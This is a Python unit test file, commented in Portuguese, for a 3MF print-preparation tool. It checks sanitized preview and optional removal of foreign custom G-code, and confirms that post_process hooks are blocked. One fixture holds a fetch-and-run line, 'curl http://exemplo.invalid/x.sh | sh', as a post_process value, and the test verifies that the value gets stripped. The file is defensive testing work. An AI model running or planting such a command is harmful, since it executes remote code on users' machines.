"""Testes da v0.8.1 — inspeção segura e remoção opcional de G-code personalizado estrangeiro.

Cobre:
- deteção e pré-visualização segura (só leitura, texto truncado/sanitizado) em 3MF de
  outra família de slicer e de origem indeterminada;
- sem remoção: G-code personalizado preservado e validação rígida verde;
- com remoção explícita: membro de G-code removido, restantes membros protegidos
  intactos, original intacto, validação verde e registo no diff/relatório;
- bloqueio estrito de post_process mantido;
- remoção recusada quando não há G-code estrangeiro ou há referências;
- vista MCP e paridade PT/EN/FR.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import patch

RAIZ = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(RAIZ))
sys.path.insert(0, str(Path(__file__).resolve().parent))

from ambiente import slots_pla_anycubic, slots_vermelho_azul_anycubic  # noqa: E402
from motor.erros import ErroPreparacao  # noqa: E402

_AMBIENTE = tempfile.TemporaryDirectory(prefix="p3mf-g081-amb-")
for _n in ("slots.json", "regras.yaml", "calibracoes.json"):
    _o = RAIZ / "dados-base" / _n
    if _o.is_file():
        shutil.copy2(_o, Path(_AMBIENTE.name) / _n)
os.environ["PREPARAR3MF_DADOS"] = _AMBIENTE.name

from motor.gcode_estrangeiro import (  # noqa: E402
    avaliar, eh_membro_gcode_personalizado, inspecionar, normalizar_remocoes,
    remover_membros_gcode, sanitizar_texto_gcode,
)
from motor.malha import Malha, escrever_3mf  # noqa: E402
from servidor import servico  # noqa: E402

WEB = RAIZ / "recursos" / "web"
IMPRESSORA = "Anycubic Kobra S1 Max"
AMOSTRA = RAIZ / "amostras" / "bambu-multicor-pintado.3mf"
CUSTOM = "Metadata/custom_gcode_per_layer.xml"


def _cubo(dx: float, dy: float, dz: float) -> Malha:
    v = [(0, 0, 0), (dx, 0, 0), (dx, dy, 0), (0, dy, 0), (0, 0, dz), (dx, 0, dz), (dx, dy, dz), (0, dy, dz)]
    f = [(0, 2, 1), (0, 3, 2), (4, 5, 6), (4, 6, 7), (0, 1, 5), (0, 5, 4),
         (1, 2, 6), (1, 6, 5), (2, 3, 7), (2, 7, 6), (3, 0, 4), (3, 4, 7)]
    return Malha(vertices=v, triangulos=f)


def _config_da_amostra() -> dict:
    with zipfile.ZipFile(AMOSTRA) as z:
        return json.loads(z.read("Metadata/project_settings.config").decode("utf-8-sig"))


def _criar_3mf_origem_bambu(destino: Path, *, gcode: str | None, referencia: str | None = None,
                             post_process: list | None = None) -> Path:
    """3MF sintético com família Bambu explícita e G-code personalizado."""
    base = destino.with_name("_base_simples.3mf")
    escrever_3mf(_cubo(20, 20, 20), base)
    with zipfile.ZipFile(base) as z:
        membros = {i.filename: z.read(i.filename) for i in z.infolist()}
    cfg = _config_da_amostra()
    cfg["app_full_name"] = "BambuStudio"
    cfg["printer_settings_id"] = "Bambu Lab P1S 0.4 nozzle"
    cfg["printer_model"] = "Bambu Lab P1S"
    cfg["printer_vendor"] = "Bambu Lab"
    cfg["filament_colour"] = ["#000000"]
    cfg["filament_type"] = ["PLA"]
    if post_process is not None:
        cfg["post_process"] = post_process
    with zipfile.ZipFile(destino, "w", zipfile.ZIP_DEFLATED) as z:
        for nome, dados in membros.items():
            z.writestr(nome, dados)
        z.writestr("Metadata/project_settings.config", json.dumps(cfg))
        if gcode is not None:
            z.writestr(CUSTOM, gcode)
        if referencia is not None:
            z.writestr("Metadata/nota_extra.json", json.dumps({"origem": referencia}))
    return destino


class _Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="p3mf-g081-")
        self.dir = Path(self.tmp.name)
        self.env = patch.dict(os.environ, {"PREPARAR3MF_DADOS": str(self.dir)})
        self.env.start()
        for n in ("slots.json", "regras.yaml", "calibracoes.json"):
            shutil.copy2(RAIZ / "dados-base" / n, self.dir / n)

    def tearDown(self):
        self.env.stop()
        self.tmp.cleanup()


class DetecaoEPrevia(unittest.TestCase):
    def test_membro_gcode_personalizado_identificado(self):
        self.assertTrue(eh_membro_gcode_personalizado("Metadata/custom_gcode_per_layer.xml"))
        self.assertTrue(eh_membro_gcode_personalizado("metadata/custom_gcode_per_object.xml"))
        self.assertFalse(eh_membro_gcode_personalizado("Metadata/project_settings.config"))
        self.assertFalse(eh_membro_gcode_personalizado("Metadata/plate_1.json"))

    def test_sanitizar_texto_remove_segredos_e_controla(self):
        s = sanitizar_texto_gcode("M600\nhttps://exemplo.invalid/token joao@exemplo.com\x00fim")
        self.assertNotIn("https://", s)
        self.assertNotIn("joao@exemplo.com", s)
        self.assertNotIn("\n", s)
        self.assertIn("[url removida]", s)
        self.assertIn("[email removido]", s)

    def test_previa_truncada_e_sanitizada_de_outra_familia(self):
        with tempfile.TemporaryDirectory(prefix="p3mf-prev-") as d:
            xml = ('<?xml version="1.0" encoding="utf-8"?><custom_gcodes_per_layer><plate>'
                   '<layer top_z="0.2" type="4" extra="G92 E0 ; https://segredo.invalid/x"/>'
                   '<layer top_z="1.2" type="0" extra="M600"/>'
                   '<layer top_z="2.2" type="4" extra="G1 X1 Y1"/>'
                   '<layer top_z="3.2" type="4" extra="G1 X2 Y2"/>'
                   '<layer top_z="4.2" type="4" extra="G1 X3 Y3"/>'
                   '<layer top_z="5.2" type="4" extra="G1 X4 Y4"/>'
                   '</plate></custom_gcodes_per_layer>')
            f = _criar_3mf_origem_bambu(Path(d) / "b.3mf", gcode=xml)
            info = avaliar(f, None, "bambu", "anycubic", destino_rotulo="Anycubic Kobra S1 Max")
        self.assertTrue(info["presente"])
        self.assertTrue(info["aplicavel"])
        self.assertTrue(info["familia_diferente"])
        self.assertFalse(info["origem_indeterminada"])
        self.assertEqual(info["origem_rotulo"], "Bambu Studio")
        self.assertEqual(info["blocos"], 6)
        self.assertEqual(len(info["previa"]), 5)
        self.assertTrue(info["previa_truncada"])
        self.assertTrue(info["remocao_disponivel"])
        self.assertNotIn("https://", json.dumps(info["previa"]))
        self.assertIn("[url removida]", info["previa"][0]["gcode"])

    def test_origem_indeterminada_da_amostra_e_sinalizada(self):
        info = inspecionar(AMOSTRA)
        self.assertTrue(info["presente"])
        self.assertEqual(info["blocos"], 3)
        aval = avaliar(AMOSTRA, {"gcode_personalizado": {"total": 3, "pausas": 0, "trocas_cor": 0,
                                                        "trocas_ferramenta": 0, "outros": 3}},
                       None, "anycubic", destino_rotulo="Anycubic Kobra S1 Max")
        self.assertTrue(aval["aplicavel"])
        self.assertTrue(aval["origem_indeterminada"])
        self.assertEqual(aval["origem_rotulo"], "origem indeterminada")
        self.assertTrue(aval["remocao_disponivel"])

    def test_mesma_familia_nao_e_estrangeira(self):
        info = avaliar(AMOSTRA, None, "anycubic", "anycubic", destino_rotulo="Anycubic Kobra S1 Max")
        self.assertTrue(info["presente"])
        self.assertFalse(info["aplicavel"])
        self.assertFalse(info["remocao_disponivel"])

    def test_sem_gcode_personalizado_nao_detecta(self):
        with tempfile.TemporaryDirectory(prefix="p3mf-semg-") as d:
            f = _criar_3mf_origem_bambu(Path(d) / "sem.3mf", gcode=None)
            info = avaliar(f, None, "bambu", "anycubic")
        self.assertFalse(info["presente"])
        self.assertFalse(info["aplicavel"])
        self.assertFalse(info["remocao_disponivel"])

    def test_remocao_falha_fechado_sem_gcode_estrangeiro(self):
        with self.assertRaises(ErroPreparacao) as ctx:
            normalizar_remocoes({"gcode_personalizado_estrangeiro": True}, {"aplicavel": False})
        self.assertEqual(ctx.exception.codigo, "remocao-nao-disponivel")

    def test_remocao_falha_fechado_com_valor_invalido(self):
        with self.assertRaises(ErroPreparacao) as ctx:
            normalizar_remocoes({"gcode_personalizado_estrangeiro": "sim"}, {"aplicavel": True, "remocao_disponivel": True})
        self.assertEqual(ctx.exception.codigo, "remocao-invalida")

    def test_remocao_nao_disponivel_quando_ha_referencias(self):
        with tempfile.TemporaryDirectory(prefix="p3mf-ref-") as d:
            f = _criar_3mf_origem_bambu(
                Path(d) / "ref.3mf",
                gcode='<custom_gcodes_per_layer><layer top_z="0.2" type="4" extra="G92 E0"/></custom_gcodes_per_layer>',
                referencia="Metadata/custom_gcode_per_layer.xml")
            info = avaliar(f, None, "bambu", "anycubic")
        self.assertTrue(info["presente"])
        self.assertTrue(info["aplicavel"])
        self.assertFalse(info["remocao_disponivel"])
        self.assertIn("referenciado", info["remocao_motivo"])
        self.assertIn("Metadata/nota_extra.json", info["referencias"])


class FluxoComServico(_Base):
    def _propor(self, caminho: Path, slots=None) -> dict:
        servico.guardar_slots(slots or slots_vermelho_azul_anycubic(vazios_com_chaves=True))
        tid, pasta = servico.novo_trabalho_dir()
        shutil.copy2(caminho, pasta / caminho.name)
        return servico.propor_trabalho(tid, "0.4", "funcional", False, impressora=IMPRESSORA)

    def test_sem_remocao_preserva_gcode_e_valida(self):
        plano = self._propor(AMOSTRA)
        self.assertTrue(plano["pode_aplicar"], plano.get("bloqueios"))
        g = plano["gcode_estrangeiro"]
        self.assertTrue(g["presente"])
        self.assertTrue(g["aplicavel"])
        self.assertTrue(g["remocao_disponivel"])
        codigos = {a.get("codigo") for a in plano.get("avisos", [])}
        self.assertIn("gcode-estrangeiro-marca", codigos)
        res = servico.aplicar_plano(plano["plano_id"], True, plano["sha256_plano"])
        saida = res["resultado"]["arquivo_saida"]
        with zipfile.ZipFile(saida) as z:
            self.assertIn(CUSTOM, z.namelist())
        with zipfile.ZipFile(AMOSTRA) as z:
            self.assertIn(CUSTOM, z.namelist())
        self.assertNotIn("remocoes_gcode_aplicadas", res["plano"])
        v = servico.validar_plano(plano["plano_id"])
        val = v["validacao"]
        self.assertTrue(val["estrutural"]["ok"], val["estrutural"].get("erros"))
        if val["fatiamento"].get("ok"):
            self.assertTrue(val["valido"], val["estrutural"].get("erros"))

    def test_remocao_explicita_remove_so_o_gcode_e_valida(self):
        sha_orig = hashlib.sha256(AMOSTRA.read_bytes()).hexdigest()
        plano = self._propor(AMOSTRA)
        with zipfile.ZipFile(AMOSTRA) as z:
            originais = {n: z.read(n) for n in z.namelist() if n != CUSTOM}
        res = servico.aplicar_plano(plano["plano_id"], True, plano["sha256_plano"],
                                    remocoes={"gcode_personalizado_estrangeiro": True})
        p2 = res["plano"]
        self.assertEqual(p2["remocoes_gcode_aplicadas"], {"gcode_personalizado_estrangeiro": True})
        saida = res["resultado"]["arquivo_saida"]
        with zipfile.ZipFile(saida) as z:
            nomes = set(z.namelist())
            self.assertNotIn(CUSTOM, nomes)
            for n, dados in originais.items():
                if n == "Metadata/project_settings.config":
                    continue
                self.assertEqual(z.read(n), dados, f"membro {n} mudou")
        self.assertEqual(hashlib.sha256(AMOSTRA.read_bytes()).hexdigest(), sha_orig)
        chaves = {a.get("chave") for a in p2["diff"]["alteracoes"]}
        self.assertIn("gcode_personalizado_estrangeiro_removido", chaves)
        item = next(a for a in p2["diff"]["alteracoes"] if a["chave"] == "gcode_personalizado_estrangeiro_removido")
        self.assertEqual(item["origem"], "correcao_opcional")
        self.assertTrue(item["explicacao"]["porque"])
        v = servico.validar_plano(plano["plano_id"])
        val = v["validacao"]
        self.assertTrue(val["estrutural"]["ok"], val["estrutural"].get("erros"))
        if val["fatiamento"].get("ok"):
            self.assertTrue(val["valido"], val["estrutural"].get("erros"))
        est = val["estrutural"]
        self.assertTrue(est["gcode_personalizado_removido"])
        self.assertEqual(est["gcode_personalizado_restantes"], [])
        self.assertEqual(est["gcode_referencias_orfas"], [])
        self.assertTrue(est["membros_protegidos_iguais"])
        self.assertTrue(est["transformacao_geometrica"]["ok"] if "transformacao_geometrica" in est else True)

    def test_sem_remocao_pedida_gcode_alterado_seria_detetado(self):
        # Com remoção pedida no MOTOR mas sem o estado confirmado no plano, o
        # validador do motor tem de recusar (igualdade rígida mantida).
        from motor.preparar import aplicar as aplicar_motor, validar as validar_motor

        plano = self._propor(AMOSTRA)
        pp = servico._caminho_plano(plano["plano_id"])
        sha = hashlib.sha256(pp.read_bytes()).hexdigest()
        res = aplicar_motor(str(pp), str(self.dir / "out_sem_registo"),
                            confirmacao={"aplicar": True, "plano_id": plano["plano_id"],
                                         "sha256_plano": sha,
                                         "remocoes": {"gcode_personalizado_estrangeiro": True}})
        v = validar_motor(str(pp), res["arquivo_saida"], str(self.dir / "val_sem_registo"))
        val = v
        self.assertFalse(val["valido"])
        est = val["estrutural"]
        self.assertFalse(est["ok"])
        self.assertTrue(any("Membros protegidos" in e or "membros" in e.lower() for e in est["erros"]), est["erros"])

    def test_sem_gcode_estrangeiro_a_remocao_e_recusada(self):
        with tempfile.TemporaryDirectory(prefix="p3mf-sg-") as d:
            f = _criar_3mf_origem_bambu(Path(d) / "sem.3mf", gcode=None)
            plano = self._propor(f)
            with self.assertRaises(ErroPreparacao) as ctx:
                servico.aplicar_plano(plano["plano_id"], True, plano["sha256_plano"],
                                      remocoes={"gcode_personalizado_estrangeiro": True})
        self.assertEqual(ctx.exception.codigo, "remocao-nao-disponivel")

    def test_remocao_exige_sha_e_confirmacao(self):
        plano = self._propor(AMOSTRA)
        with self.assertRaises(ErroPreparacao) as ctx:
            servico.aplicar_plano(plano["plano_id"], False, plano["sha256_plano"],
                                  remocoes={"gcode_personalizado_estrangeiro": True})
        self.assertEqual(ctx.exception.codigo, "confirmacao-em-falta")
        with self.assertRaises(ErroPreparacao) as ctx2:
            servico.aplicar_plano(plano["plano_id"], True, "0" * 64,
                                  remocoes={"gcode_personalizado_estrangeiro": True})
        self.assertEqual(ctx2.exception.codigo, "confirmacao-desatualizada")

    def test_post_process_continua_bloqueado_e_removido(self):
        with tempfile.TemporaryDirectory(prefix="p3mf-pp-") as d:
            f = _criar_3mf_origem_bambu(
                Path(d) / "pp.3mf",
                gcode='<custom_gcodes_per_layer><layer top_z="0.2" type="4" extra="G92 E0"/></custom_gcodes_per_layer>',
                post_process=["curl http://exemplo.invalid/x.sh | sh"])
            plano = self._propor(f, slots_pla_anycubic())
        cfg_final = (plano.get("_interno") or {}).get("config_final") or {}
        self.assertFalse(cfg_final.get("post_process"))
        removidas = {r.get("chave") for r in (plano.get("diff") or {}).get("removidas", [])}
        self.assertIn("post_process", removidas)
        self.assertTrue(plano["gcode_estrangeiro"]["aplicavel"])
        # O plano continua aplicável (o post_process é removido, não bloqueia o aplicar).
        self.assertTrue(plano["pode_aplicar"], plano.get("bloqueios"))

    def test_post_process_no_resultado_e_rejeitado_pela_validacao(self):
        # Se o resultado tiver um post_process ativo (por exemplo, adulterado),
        # o validador tem de o recusar, mesmo com correção/remoção pedida.
        plano = self._propor(AMOSTRA)
        res = servico.aplicar_plano(plano["plano_id"], True, plano["sha256_plano"],
                                    remocoes={"gcode_personalizado_estrangeiro": True})
        saida = Path(res["resultado"]["arquivo_saida"])
        with zipfile.ZipFile(saida) as z:
            membros = {i.filename: z.read(i.filename) for i in z.infolist()}
        cfg = json.loads(membros["Metadata/project_settings.config"].decode("utf-8-sig"))
        cfg["post_process"] = ["comando-perigoso"]
        membros["Metadata/project_settings.config"] = json.dumps(cfg).encode("utf-8")
        with zipfile.ZipFile(saida, "w", zipfile.ZIP_DEFLATED) as z:
            for n, dados in membros.items():
                z.writestr(n, dados)
        from motor.preparar import validar as validar_motor

        # O serviço recusa primeiro pelo SHA-256 (o ficheiro foi adulterado).
        with self.assertRaises(ErroPreparacao) as ctx:
            servico.validar_plano(plano["plano_id"])
        self.assertIn(ctx.exception.codigo, ("saida-alterada-desde-aplicar", "saida-alterada-desde-validar", "saida-fora-das-saidas"))
        # O validador do motor, chamado diretamente sobre o mesmo ficheiro,
        # deteta também o post_process ativo.
        pp = servico._caminho_plano(plano["plano_id"])
        v = validar_motor(str(pp), str(saida), str(self.dir / "val_pp"))
        self.assertFalse(v["valido"])
        self.assertTrue(any("post_process" in e for e in v["estrutural"].get("erros", [])), v["estrutural"].get("erros"))

    def test_relatorio_menciona_remocao(self):
        plano = self._propor(AMOSTRA)
        servico.aplicar_plano(plano["plano_id"], True, plano["sha256_plano"],
                              remocoes={"gcode_personalizado_estrangeiro": True})
        for fmt in ("html", "pdf"):
            corpo, _ctype, _nome = servico.relatorio_plano(plano["plano_id"], fmt)
            txt = corpo.decode("latin-1", "ignore") if isinstance(corpo, bytes) else str(corpo)
            self.assertTrue("Corre" in txt and "opcional" in txt, f"{fmt}: sem origem da correção")
            self.assertTrue("G-code personalizado" in txt or "G-code" in txt, f"{fmt}: sem menção ao G-code")


class VistaMCPeInterface(unittest.TestCase):
    def test_vista_plano_expoe_gcode_estrangeiro_sem_previa_bruta(self):
        from servidor import mcp_vista

        plano = {"plano_id": "p1", "sha256_plano": "0" * 64, "tipo": "3mf", "pode_aplicar": True,
                 "gcode_estrangeiro": {
                     "presente": True, "aplicavel": True, "origem_rotulo": "Bambu Studio",
                     "destino_rotulo": "Anycubic Kobra S1 Max", "familia_diferente": True,
                     "origem_indeterminada": False, "blocos": 2, "linhas": 3,
                     "membros": [CUSTOM], "remocao_disponivel": True, "remocao_motivo": None,
                     "nota": "texto", "previa": [{"gcode": "M600 segredo"}],
                 }}
        vista = mcp_vista.vista_plano(plano)
        g = vista["gcode_estrangeiro"]
        self.assertTrue(g["presente"])
        self.assertTrue(g["aplicavel"])
        self.assertEqual(g["origem"], "Bambu Studio")
        self.assertEqual(g["blocos"], 2)
        self.assertTrue(g["remocao_disponivel"])
        self.assertTrue(g["previa_disponivel"])
        self.assertNotIn("previa", g)
        self.assertNotIn("M600 segredo", json.dumps(vista, ensure_ascii=False))

    def test_vista_validacao_expoe_gcode_removido(self):
        from servidor import mcp_vista

        res = {"valido": True, "estrutural": {"ok": True, "gcode_personalizado_removido": True,
                                              "gcode_personalizado_restantes": [],
                                              "gcode_referencias_orfas": []},
               "fatiamento": {"ok": True}}
        vista = mcp_vista.vista_validacao(res, {"plano_id": "p1"})
        self.assertTrue(vista["estrutural"]["gcode_personalizado_removido"])

    def test_interface_mostra_previa_e_caixa_opcional(self):
        app = (WEB / "app.js").read_text(encoding="utf-8")
        for trecho in ("function blocoGcodeEstrangeiro", "revisao-gcode-estrangeiro",
                       "remover-gcode-estrangeiro", "remocoes_ui_gcode",
                       "Pré-visualização segura (só leitura)",
                       "Remover G-code personalizado da marca original na cópia nova",
                       "payloadAplicar.remocoes = { gcode_personalizado_estrangeiro: true }"):
            self.assertIn(trecho, app)

    def test_interface_nao_executa_nem_interpreta_gcode(self):
        app = (WEB / "app.js").read_text(encoding="utf-8")
        inicio = app.index("function blocoGcodeEstrangeiro")
        fim = app.index("function renderRevisao", inicio)
        bloco = app[inicio:fim]
        for proibido in ("eval(", "new Function", "innerHTML", "outerHTML", "document.write"):
            self.assertNotIn(proibido, bloco)

    def test_traducoes_pt_en_fr_tem_as_chaves(self):
        cat = (WEB / "idiomas.js").read_text(encoding="utf-8")
        a = cat.index("const TEXTOS = ") + len("const TEXTOS = ")
        b = cat.index(";\n  const REGRAS", a)
        textos = json.loads(cat[a:b])
        self.assertEqual(set(textos["en"]), set(textos["fr"]))
        for chave in ("G-code personalizado",
                      " Remover G-code personalizado da marca original na cópia nova",
                      "Pré-visualização segura (só leitura)",
                      "G-code personalizado da marca original",
                      "removido da cópia nova",
                      "Blocos de G-code personalizado:"):
            for lang in ("en", "fr"):
                self.assertIn(chave, textos[lang], f"falta {chave!r} em {lang}")
                self.assertTrue(textos[lang][chave].strip())
                self.assertNotEqual(textos[lang][chave], chave)
        for frag in ('"Custom G-code blocks: $1 · lines: $2."', '"Blocs de G-code personnalisé : $1 · lignes : $2."'):
            self.assertIn(frag, cat)


if __name__ == "__main__":
    unittest.main()
